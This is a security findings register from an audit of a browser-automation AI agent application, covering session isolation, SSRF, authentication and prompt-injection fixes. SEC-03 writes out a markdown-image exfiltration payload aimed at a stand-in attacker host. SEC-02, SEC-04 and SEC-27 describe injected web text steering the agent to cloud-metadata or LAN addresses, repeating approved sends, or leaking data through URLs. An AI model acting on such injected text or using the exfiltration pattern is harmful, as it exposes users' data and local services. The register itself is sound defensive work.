# Direct Act — Security Findings Register
Audit date: 2026-12-06 · Scope: whole repository (backend/, frontend/, start.ps1, dependency manifests, git history).
Status legend: CONFIRMED = reproduced from code/tests · POTENTIAL = plausible, not reproduced · N/A = not applicable.
Remediation: FIXED+VERIFIED (code changed and a test proves it) · PARTIAL · ACCEPTED (residual risk).
CVSS: CVSS 4.0 vectors are given only where the preconditions are clear; otherwise "not scored" (no invented scores).

---
## SEC-01 — Chrome sessions shared between Direct Act accounts  (P0)
- Category: Access control / browser session isolation · Layer: Chrome & browser · Severity: **Critical** · Confidence: High · Status: CONFIRMED
- Component: PersistentBrowserSessionManager · Files: `backend/app/services/browser_session.py` (`managed_profile_dir`, `connect`, `_open`, `page_for_session`, `status`, `close_browser`), `api/routes/chrome.py`
- Root cause: the managed Chrome user-data dir and the CDP connection were keyed by Chrome profile id only (`chrome-profiles/<slug>`, `_connections[profile_id]`). Authorization is per Direct Act user, but the browser behind it was shared.
- Attack: any second account on the same backend (registration is open; any local process can reach 127.0.0.1:8000) authorizes the same profile name → receives the first user's already signed-in Chrome window, its cookies-backed sessions and tabs, and can run tasks in it.
- Preconditions: a second account (trivial). Impact: full takeover of the victim's authenticated web sessions (mail, banking …) through the agent.
- Evidence: code review; regression test `test_accounts_never_share_a_chrome_profile_session` failed on the old layout.
- Existing mitigation: none. Missing control: per-user browser isolation.
- Fix: directory `chrome-profiles-v2/u-<sha256(user)[:16]>/<slug>` (0700), connection/lock/tab keys `(user, profile)`; legacy dirs adopted only when exactly one user authorized that profile (`_adopt_legacy_dir`), otherwise left untouched.
- Complexity: Medium · Tests: `tests/test_browser_session.py::test_accounts_never_share_a_chrome_profile_session`, `::test_legacy_profile_dir_adopted_only_by_its_single_owner`, real-Chrome `test_browser_real_chrome.py`.
- Remediation: **FIXED+VERIFIED**. CVSS 4.0: AV:L/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:N/SC:H/SI:H/SA:N (local, low-privilege account).

## SEC-02 — Agent can be steered into the local network / cloud metadata (SSRF-style)  (P1)
- Category: SSRF / excessive agency · Layer: Network & navigation · Severity: High · Confidence: High · Status: CONFIRMED
- Files: `services/security_guard.py:124-156` (scheme + keyword list only), `services/browser/actions.py` (navigate/new_tab/read_document; `max_redirects=5`), `services/browser/agent.py`
- Root cause: URL policy allowed any http(s) host; `read_document` fetched with the browser's network stack and followed redirects; clicks could land anywhere.
- Attack: a web page or PDF (indirect prompt injection) tells the planner to open `http://192.168.1.1/…`, `http://localhost:…/admin` or `http://169.254.169.254/latest/meta-data/`, or a link/redirect does it; content is read back into the conversation/memory.
- Impact: access to router/NAS/dev services on the user's LAN and, on cloud hosts, instance credentials.
- Fix: new `services/browser/network_policy.py` — BLOCK metadata/link-local/unspecified/multicast/reserved (incl. decimal/hex/shorthand IPv4 and IPv4-mapped IPv6); CONFIRM loopback/private/CGNAT/ULA/local names unless the user's own instruction names the host; DNS resolution check; enforced in `action_policy.classify_action` (DENY/CONFIRM), the agent (resolved check), the executor (`guard_destination`), `read_document` (manual redirect loop, every hop checked) and after clicks (`_contain_internal_navigation` goes back).
- Tests: `tests/test_security.py` (24 parametrized cases + policy), real Chrome `test_interactions_real.py::test_click_into_local_network_is_undone`, `test_documents_real.py::test_document_fetch_never_follows_redirects_into_metadata`.
- Remediation: **FIXED+VERIFIED** (residual: DNS rebinding, see SEC-18). Not scored.

## SEC-03 — Markdown images enable zero-click data exfiltration from model output  (P1)
- Category: LLM05 improper output handling · Layer: Frontend · Severity: High · Confidence: High · Status: CONFIRMED
- Files: `frontend/src/features/workspace/Markdown.jsx` (react-markdown default renders `<img>`)
- Attack: injected page text makes the summary contain `![x](https://attacker/?d=<conversation data>)`; the browser fetches it automatically.
- Fix: images rendered as text, only http(s)/mailto links, raw HTML skipped; production CSP `img-src 'self' data: blob:`.
- Tests: `frontend/src/lib/__tests__/markdown.test.js` (3). Remediation: **FIXED+VERIFIED**.

## SEC-04 — Approval of a consequential in-page action was reusable within a task  (P1)
- Category: Authorization / replayable approval · Layer: Action authorization · Severity: High · Confidence: High · Status: CONFIRMED
- Files: `services/browser/agent.py` `_perform` (`ctx.approved` set never consumed)
- Attack/impact: user approves one "Send"/"Pay"; a second identical action on the same page (e.g. after injected instruction "send it again to …") executes without asking.
- Fix: approvals are single-use — consumed after the action succeeds (kept only for retry after failure).
- Test: real Chrome `test_browser_agent_real.py::test_approval_is_single_use_for_repeated_consequential_actions`. Remediation: **FIXED+VERIFIED**.

## SEC-05 — JWT sent in the WebSocket URL  (P1)
- Category: Sensitive data exposure (CWE-598) · Layer: API/WebSocket · Severity: Medium · Status: CONFIRMED
- Files: `api/routes/websocket.py` (`?token=`), `frontend/src/lib/socket.js`
- Impact: token captured in uvicorn access logs, proxy logs, crash reports. Fix: token in `Sec-WebSocket-Protocol: directact.v1, <jwt>`; server echoes `directact.v1`; `?token=` kept only for backward compatibility. Also added an Origin check (cross-site WebSocket hijacking defence): only configured app origins or the backend's own origin.
- Tests: `test_security.py::test_websocket_token_via_subprotocol_and_origin_checks`. Remediation: **FIXED+VERIFIED**.

## SEC-06 — No rate limiting (password guessing, resource abuse)  (P1)
- Category: API4 unrestricted resource consumption / brute force · Severity: Medium · Status: CONFIRMED
- Files: `api/routes/auth.py`, `api/routes/websocket.py`
- Fix: `core/rate_limit.py`; login 30/5 min per IP + lockout after 8 failures per account for 15 min; register 10/h per IP; WebSocket 120 frames/min and 20 instructions/min per user.
- Tests: `test_login_lockout_after_repeated_failures`, `test_registration_is_rate_limited`, `test_rate_limiter_window`. Remediation: **FIXED+VERIFIED**.

## SEC-07 — Document parsing blocks the event loop; downloads unbounded  (P2)
- Category: DoS / unsafe file handling · Severity: Medium · Status: CONFIRMED
- Files: `services/browser/actions.py` (`extract_document` called synchronously), `documents.py`
- Fix: `extract_document_async` (thread + 45 s timeout), per-page text cap, pypdf pinned to 7.2.0 (built-in decompression limits), downloads capped at 200 MB, files 0600 in 0700 dirs; executables already refused.
- Tests: `test_document_parsing_is_time_limited`, real-Chrome document tests. Remediation: **FIXED+VERIFIED**.

## SEC-08 — Vulnerable / unmaintained dependencies  (P2)
- Backend (pip-audit): python-jose 3.3.0 (CVE-2024-33663, CVE-2024-33664, CVE-2024-29370, CVE-2026-85394; not exploitable as configured — HS256 pinned, no JWE — but unmaintained, pulls ecdsa CVE-2024-23342), protobuf 4.25.9 (CVE-2026-0994 via google-generativeai).
- Frontend (npm audit): axios, react-router(-dom), vite, follow-redirects, nanoid, postcss, source-map-js; dev-only vitest/tinypool/@vitest/mocker.
- Fix: python-jose → PyJWT 2.15.1; google-generativeai 0.8.5 + protobuf 5.29.6; pypdf pinned; `npm audit fix` + vitest 5.1.2; ranges raised to fixed versions.
- Verification: `pip-audit -r requirements.txt` → no known vulnerabilities; `npm audit` → 0. Remediation: **FIXED+VERIFIED**.

## SEC-09 — Missing security headers / CSP / clickjacking protection  (P2)
- Files: `app/main.py`, `frontend/index.html`, `vite.config.js`
- Fix: `core/security_headers.py` (nosniff, X-Frame-Options DENY, Referrer-Policy, COOP, Permissions-Policy, CSP per path: API `default-src 'none'`, SPA policy with `frame-ancestors 'none'`, Cache-Control no-store on API); production build injects a strict CSP meta (no inline scripts — theme init moved to `/theme-init.js`).
- Tests: `test_security_headers`; e2e under CSP with 0 console errors. Remediation: **FIXED+VERIFIED**.

## SEC-10 — Keyword URL blocklist gives false assurance  (P3)
- `security_guard.py:128` ("malicious", "phishing", …) — trivially bypassed. Kept (harmless) but no longer relied on; real controls are SEC-02 + scheme policy. Remediation: **ACCEPTED/documented**.

## SEC-11 — Untrusted web/document text not delimited in prompts  (P2)
- Category: LLM01 indirect prompt injection · Files: `agent.py` `_planner_prompt`, `_verify_done`; `memory_context.py`
- Fix: page snapshot, history and remembered extractions wrapped in `<untrusted_*>` blocks with look-alike delimiters stripped; explicit rule that only TASK and user replies are instructions. Deterministic policy (SEC-02/04, existing CONFIRM/USER_ONLY/DENY) remains the real control.
- Test: `test_page_instructions_are_fenced_as_untrusted`. Remediation: **FIXED+VERIFIED** (residual: prompt injection cannot be fully prevented — see residual risks).

## SEC-12 — Internal exception text returned to clients  (P3)
- `websocket.py` sent `str(orch_err)`. Fix: generic message, details only in server log. **FIXED** (code review).

## SEC-13 — Unbounded WebSocket payloads  (P2)
- Fix: frames > 64 000 chars rejected; instructions > 8 000 chars refused; non-object JSON rejected; `target_engine` whitelisted. Test: `test_oversized_chat_message_is_refused`. **FIXED+VERIFIED**.

## SEC-14 — Default bind host 0.0.0.0 (config)  (P3)
- `core/config.py:26` (bandit B104). start.ps1 already binds 127.0.0.1. Fix: default 127.0.0.1. **FIXED** (bandit clean).

## SEC-15 — Weak password policy, login timing difference  (P3)
- Fix: new passwords ≥ 8 chars (frontend + backend), dummy bcrypt check for unknown e-mails, identical errors. Registration still reports duplicate e-mail (usability; rate-limited). Test: `test_password_policy_and_generic_errors`. **FIXED+VERIFIED**.

## SEC-16 — Tokens not revocable; stored in localStorage  (P2)
- Fix: `users.token_version` (additive migration), carried as `tv` claim; `POST /auth/logout` revokes all tokens; Settings → Sign out calls it. Tokens also require `exp`/`sub`, algorithm pinned. localStorage storage remains (XSS surface reduced by CSP + safe rendering) → residual.
- Tests: `test_logout_revokes_existing_tokens_everywhere`, `test_jwt_validation_rejects_forged_and_unsafe_tokens`. **PARTIAL (revocation FIXED+VERIFIED; storage ACCEPTED)**.

## SEC-17 — Unauthenticated local CDP endpoint  (POTENTIAL, P3)
- Chrome exposes CDP on 127.0.0.1:<random port> with no authentication; any process of the same OS user can attach. Mitigations in place: separate user-data dir (Chrome 136+ requirement; different encryption key), loopback only, random port, per-user dirs (0700). Cannot be fully fixed without `--remote-debugging-pipe` architecture. **ACCEPTED** (see residual risks).

## SEC-18 — DNS rebinding / TOCTOU on navigation checks  (POTENTIAL, P3)
- The policy resolves names once; Chrome resolves again. Mitigated by post-navigation containment (SEC-02) for clicks. **ACCEPTED**.

## SEC-19 — Frontend run by the Vite dev server in start.ps1  (P3)
- Dev server is not a production server (several 2026 Vite advisories were dev-server file-read issues). Vite upgraded to 8.4.1, bound to 127.0.0.1. Recommendation: serve `frontend/dist` from the backend for production. **PARTIAL**.

## SEC-20 — Action log stored raw instructions (possible secrets at rest)  (P3)
- `orchestrator._log_action` now applies the memory redactor (passwords, card numbers, codes, tokens). **FIXED** (redactor unit-tested in test_memory.py / test_security.py).

---
## Verified as not vulnerable (N/A)
| Area | Evidence |
|---|---|
| SQL injection | ORM parameterisation everywhere; FTS5 query terms quoted and parameter-bound (`memory_service.search`). |
| Object-level authorization (sessions, messages, actions, memory, artifacts) | Ownership checks in every route; tests `test_user_isolation`, memory API cross-user tests, WS 4003 on foreign session. |
| XSS via raw HTML | No `dangerouslySetInnerHTML`; markdown `skipHtml`; React escaping. |
| CSRF | Bearer header auth, no cookies. |
| CORS | Explicit origins (no `*`). |
| File upload / path traversal | No upload endpoint; artifact names sanitized, files served only by DB id after owner check. |
| HITL replay / wrong task / stale ids | Server binds reply to intervention_id + session + user + task, rejects stale/duplicate/expired (tests in test_hitl_manager.py). |
| Credentials | Agent never types passwords/card data/codes (USER_ONLY); no cookie/password extraction anywhere; secrets scan of git history: 0 hits. |
| JWT signing secret | Generated per install (0600 file), weak defaults refused (test_config_secret.py). |

---
# Milestone 2 — final hardening (2026-12-06)
Status legend from here on: **FIXED AND VERIFIED** · **IMPLEMENTED BUT NOT FULLY VERIFIED** · **PARTIALLY MITIGATED** ·
**NOT FIXED** · **ACCEPTED RESIDUAL RISK**. "Verified" means an automated test that exercises the fix ran and
passed in this session (Linux, real Google Chrome, local fixtures). Windows host and live-model runs: **NOT RUN**.

Status updates for earlier findings:
| ID | Earlier status | Now |
|---|---|---|
| SEC-04 approval replay | single-use after success | superseded by SEC-26 (no caching at all) — **FIXED AND VERIFIED** |
| SEC-05 token in WS URL | subprotocol JWT, `?token=` still accepted | `?token=` now refused (close 4001); cookie/opaque-session auth — **FIXED AND VERIFIED** |
| SEC-15 password policy | ≥ 8 chars | superseded by SEC-29 — **FIXED AND VERIFIED** |
| SEC-16 token storage | revocation fixed, localStorage accepted | superseded by SEC-24 — **FIXED AND VERIFIED** |
| SEC-17 unauthenticated CDP TCP port | accepted | superseded by SEC-23 — default pipe: **IMPLEMENTED BUT NOT FULLY VERIFIED** (Linux verified, Windows NOT RUN); opt-in TCP mode: **ACCEPTED RESIDUAL RISK** |
| SEC-18 DNS rebinding | accepted | superseded by SEC-22 — **FIXED AND VERIFIED** in default pipe mode |
| SEC-19 Vite dev server | partial | superseded by SEC-25 — **FIXED AND VERIFIED** (start.ps1 itself NOT RUN on Windows) |

| ID | Finding | Fix (files) | Evidence | Status |
|---|---|---|---|---|
| SEC-21 | `read_document` fetched through Playwright's driver (`context.request`) with copied cookies, outside Chrome's network stack and any browser-level egress control | CDP `Network.loadNetworkResource` + `IO.read` stream with 25 MB cap (actions.py `_load_in_chrome`) | test_browser_pipe_proxy::test_documents_load_inside_chrome_through_the_proxy; test_documents_real (4) | FIXED AND VERIFIED |
| SEC-22 | Network checks were URL pre-checks only: DNS rebinding (check-then-resolve), sub-resources, iframes, redirects, fetch() never checked | DNS-pinning egress proxy for the automation Chrome (`egress_proxy.py`): every connection is resolved once, **all** answers validated, connection made to the validated IP; metadata/link-local/reserved always refused; private needs a task-scoped host:port grant or the user's saved allowlist; `--proxy-bypass-list=<-loopback>` removes Chrome's implicit localhost bypass; WebRTC limited to proxied UDP | test_egress_proxy (28 incl. rebinding resolver, mapped/6to4 IPv6, literal vs name, grant revocation); test_browser_pipe_proxy (real Chrome: unapproved LAN blocked, iframe/img/fetch/redirect never reach the service, rebinding blocked) | FIXED AND VERIFIED (pipe mode). WebRTC switch: IMPLEMENTED BUT NOT FULLY VERIFIED. TCP opt-in mode: PARTIALLY MITIGATED (no proxy, see SEC-38) |
| SEC-23 | CDP on a TCP loopback port: any local process of the same OS user could attach | Default `BROWSER_CDP_TRANSPORT=pipe`: Chrome started with `--remote-debugging-pipe` via `launch_persistent_context(ignore_default_args=True)` and an explicit argument list (no `--no-sandbox`, `--password-store=basic`, `--disable-extensions`, `--enable-automation`). No DevToolsActivePort file, no listening port. Existing Chrome is never killed; a profile locked by another Chrome → PROFILE_IN_USE. No CDP password is claimed to exist | test_pipe_transport_opens_no_debugging_port (Linux) | IMPLEMENTED BUT NOT FULLY VERIFIED (Windows NOT RUN). Trade-off: pipe-mode Chrome closes when the backend stops |
| SEC-24 | Bearer JWT readable by JavaScript (localStorage) | Opaque random session token in HttpOnly SameSite=Strict cookie (`__Host-da_session` + Secure over HTTPS), DB stores only SHA-256; 24 h idle / 7 d absolute expiry; HMAC CSRF token required for cookie-authenticated unsafe methods + Origin and Sec-Fetch-Site checks; login/register Origin check (login CSRF); token never returned to browsers (only to clients that send no Origin/Fetch-Metadata); JWT issuance and acceptance removed, PyJWT dropped; legacy `directact_token` purged from localStorage on load; sign out (this session) and sign out everywhere | test_security (14 auth/session/CSRF tests incl. a correctly signed legacy JWT being refused); e2e flows (real Chrome, built SPA) | FIXED AND VERIFIED (HTTPS `__Host-` variant: IMPLEMENTED BUT NOT FULLY VERIFIED — no HTTPS deployment in scope) |
| SEC-25 | UI served by the Vite dev server | Backend serves `frontend/dist` (`core/spa.py`): SPA fallback, immutable cache for hashed `/assets`, `no-store` index, `no-cache` other files, dotfiles/`.map`/traversal → 404, API/WS paths never fall back; `sourcemap: false`; start.ps1 builds then starts backend only, `-Dev` for Vite; README updated | test_spa_serving (5); e2e against the backend-served build | FIXED AND VERIFIED (start.ps1 NOT RUN on Windows) |
| SEC-26 | Approval cache keyed by (label, URL) let a retry with changed parameters reuse an approval | No approval caching; every CONFIRM asks; message shows exact text/address/option; fingerprint (sha256 of all parameters + page URL) recorded with the decision | test_adversarial_real::test_approval_does_not_carry_over_to_repeated_or_changed_actions; test_browser_agent_real single-use test | FIXED AND VERIFIED |
| SEC-27 | Navigation to an unnamed host with data in the URL (exfiltration channel) was ALLOW | CONFIRM when host not named/visited and query+fragment > 120 chars (`_task_scope_check`) | test_hidden_exfiltration_instruction_needs_approval_with_exact_address | PARTIALLY MITIGATED (short payloads, known hosts and other channels remain — see residual R-1) |
| SEC-28 | Hard account lockout after 8 failures (victim lock-out DoS) | Progressive per-account backoff 1 s → 2 s → … ≤ 5 min after 5 free failures; attempts during the pause are refused and not counted; resets on success; per-IP limit kept; unknown e-mails behave identically | test_login_backoff_grows_and_cannot_be_stretched, test_backoff_pause_is_capped | FIXED AND VERIFIED (in-process state resets on restart) |
| SEC-29 | 8-character minimum | ≥ 15 chars (NIST SP 800-63B-4), ≤ 128, any characters, no composition rules; refuses common/repetitive/sequential and e-mail/name-based passwords; UI guidance | test_weak_passwords_are_refused (6), test_password_built_on_email_is_refused | FIXED AND VERIFIED (blocklist is small; no breached-password corpus offline) |
| SEC-30 | No quotas | Chrome windows 2/user, 4 total; downloaded files 2 GB/user; conversations 500/user + 60/hour; registration 10/h/IP + 200/day + `ALLOW_REGISTRATION=false` switch | test_quota_limits_chrome_windows_per_user, test_conversation_quota, test_download_refused_when_user_storage_quota_is_full, test_registration_can_be_disabled | FIXED AND VERIFIED |
| SEC-31 | WebSocket authenticated only at handshake | Session revalidated on every message; logout/logout-all closes sockets (4001); cookie WS auth requires a browser Origin; client re-checks sign-in on 4001 | test_logout_closes_live_websocket, test_revoked_session_cannot_send_further_messages; e2e second-browser sign-out | FIXED AND VERIFIED |
| SEC-32 | Status API exposed CDP port and local profile paths | Removed from API (`as_dict`) and logs | asserted in test_pipe_transport_opens_no_debugging_port | FIXED AND VERIFIED |
| SEC-33 | Memory records had no explicit trust; recalled page text not fenced | Code-derived `meta.trust` (user / agent_verified / agent_unverified / external), `origin`, `verified`, `user_confirmed` (content cannot raise it); recalled external text labelled and fenced in `<untrusted_memory>` with tag-escape removal | test_page_text_cannot_raise_its_own_trust, test_remembered_page_text_is_fenced_and_labelled_untrusted | FIXED AND VERIFIED |
| SEC-34 | Downloads allowed whenever the model asked | CONFIRM unless the user's request is about a file/download/save/export/report… | test_download_without_file_intent_needs_approval | FIXED AND VERIFIED |
| SEC-35 | *New (found by the new tests)*: 240.0.0.0/4, 0/8, 198.18/15, 192.0.2/24, 6to4/Teredo etc. were classed "private" (approvable) because Python marks them `is_private` | `_ip_level` rewritten: only loopback, RFC 1918, CGNAT, ULA are approvable; every other non-global range BLOCK; IPv4-mapped IPv6 unwrapped | test_metadata_link_local_reserved_never_allowed_even_with_grant (13 cases) | FIXED AND VERIFIED |
| SEC-36 | *New*: naming a private host (e.g. the start URL 127.0.0.1:8000) authorized every port on it at the agent layer | Agent network check is host:port scoped (`_net_check`, `intended_ports`) matching the proxy grants | test_unnamed_private_service_needs_approval | FIXED AND VERIFIED |
| SEC-37 | *New*: a password/card value proposed by the model was echoed in the "do it yourself" prompt and task history | Secret-field type actions are labelled "type a secret value into …" | test_credentials_and_card_numbers_are_never_typed | FIXED AND VERIFIED |
| SEC-38 | *New*: `Network.loadNetworkResource` follows redirects inside Chrome; CDP `Fetch` interception does not see these requests (verified experimentally), so without the proxy redirect hops are unchecked | Default mode uses the proxy. Opt-in TCP mode: cookie-less redirect pre-flight that refuses any hop to a blocked/unapproved address | test_document_fetch_never_follows_redirects_into_metadata (no proxy) | PARTIALLY MITIGATED (TCP mode only; server can answer the browser differently) |
| SEC-39 | *New*: e-mail addresses compared case-sensitively (duplicate accounts differing only by case; login by case) | Normalised to lower case on register; case-insensitive lookup | test_email_is_case_insensitive_for_duplicates_and_login | FIXED AND VERIFIED |
